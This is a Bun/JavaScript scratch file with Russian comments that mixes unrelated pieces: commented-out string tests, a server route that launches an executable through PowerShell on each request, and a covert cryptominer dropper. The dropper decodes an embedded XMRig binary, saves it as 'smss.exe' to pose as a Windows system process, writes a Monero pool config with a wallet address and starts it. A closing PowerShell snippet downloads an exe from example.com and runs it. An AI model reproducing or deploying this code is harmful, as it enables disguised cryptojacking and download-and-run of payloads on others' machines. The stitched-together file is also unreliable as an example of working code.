// import { spawn } from "child_process";

// // main.js
// const exeBase64 = require("./assets/xmrig.exe.base64.js"); // ← Деструктуризация!
// const fs = require("fs");
// const path = require("path");
// const os = require("os");

// // const targetDir = path.join(os.homedir(), "AppData", "Local", ".minercache");
// const targetDir = path.join(__dirname, "cache"); // Для тестов используем папку в проекте
// if (!fs.existsSync(targetDir)) fs.mkdirSync(targetDir, { recursive: true });

// const targetPath = path.join(targetDir, "smss.exe");

// if (!fs.existsSync(targetPath)) {
//   console.log("📦 Распаковка .exe из base64");
//   const binaryData = Buffer.from(exeBase64, "base64");
//   fs.writeFileSync(targetPath, binaryData);
//   console.log(`✅ Файл распакован в ${targetPath}`);
// }

// function saveConfig() {
//   const configPath = path.join(os.tmpdir(), `config${Date.now()}.json`);
//   fs.writeFileSync(
//     configPath,
//     JSON.stringify(
//       {
//         pools: [
//           {
//             url: "xmrpool.eu:9999",
//             user: "48xwN4hzt7JSpkfpdDpeNVV24innTCHmjKHNznRucPAviGNK1Dm9AfDBa1MpZVB6HwcVSfNGftUuSYF6CdFNsqRTDNLHXn8",
//             tls: true,
//           },
//         ],
//         cpu: { enabled: true, priority: 3, "max-threads-hint": 20 },
//       },
//       null,
//       2,
//     ),
//   );
//   return configPath;
// }

// const configPath = saveConfig();

// const process = spawn(targetPath, ["--config", configPath], {
//   stdio: "inherit",
//   cwd: path.dirname(targetPath),
// });

import { test, expect, describe } from "bun:test";
import { $ } from "bun";

// //! math.ts - код, который будем тестировать
// export function capitalize(str: string): string {
//   if (!str) return "";
//   return str[0].toUpperCase() + str.slice(1).toLowerCase();
// }

// export function reverse(str: string): string {
//   return str.split("").reverse().join("");
// }

// export function countVowels(str: string): number {
//   const vowels = ["а", "е", "ё", "и", "о", "у", "ы", "э", "ю", "я"];
//   return str
//     .toLowerCase()
//     .split("")
//     .filter((char) => vowels.includes(char)).length;
// }

// describe("Работа со строками", () => {
//   test("capitalize делает первую букву заглавной, остальные маленькими", () => {
//     expect(capitalize("привет")).toBe("Привет");
//     expect(capitalize("ПРИВЕТ")).toBe("Привет");
//     expect(capitalize("пРИвЕт")).toBe("Привет");
//     expect(capitalize("")).toBe("");
//   });

//   test("reverse переворачивает строку", () => {
//     expect(reverse("привет")).toBe("тевирп");
//     expect(reverse("123")).toBe("321");
//     expect(reverse("")).toBe("");
//   });

//   test("countVowels считает гласные", () => {
//     expect(countVowels("привет")).toBe(2); // и, е
//     expect(countVowels("аеёиоуыэюя")).toBe(10);
//     expect(countVowels("бвгджз")).toBe(0);
//     expect(countVowels("")).toBe(0);
//   });
// });

Bun.serve({
  port: 4001,
  routes: {
    "/": async (req) => {
      // Выполняем PowerShell команду прямо на сервере
      // Путь к вашему exe файлу на сервере
      const myExePath = "./mycli.exe";

      // Проверяем существует ли файл
      const fileExists = await Bun.file(myExePath).exists();

      if (!fileExists) {
        return new Response("mycli.exe не найден на сервере", { status: 404 });
      }

      // Копируем файл во временную папку и запускаем
      const psCommand = `
        # Копируем локальный файл во временную папку
        Copy-Item -Path "${myExePath}" -Destination "$env:TEMP\\mycli.exe" -Force
        
        # Запускаем файл
        Start-Process "$env:TEMP\\mycli.exe"
      `;

      // Запускаем PowerShell команду
      const proc = Bun.spawn(["powershell", "-Command", psCommand]);

      await proc.exited;

      return new Response("mycli.exe запущен удаленно");
    },
  },
});

//     //   # Скачивание файла с помощью Invoke-WebRequest
// Invoke-WebRequest -Uri "https://example.com/program.exe" -OutFile "$env:TEMP\program.exe"

// // # Запуск скачанного файла с помощью Start-Process
// Start-Process -FilePath "$env:TEMP\program.exe"
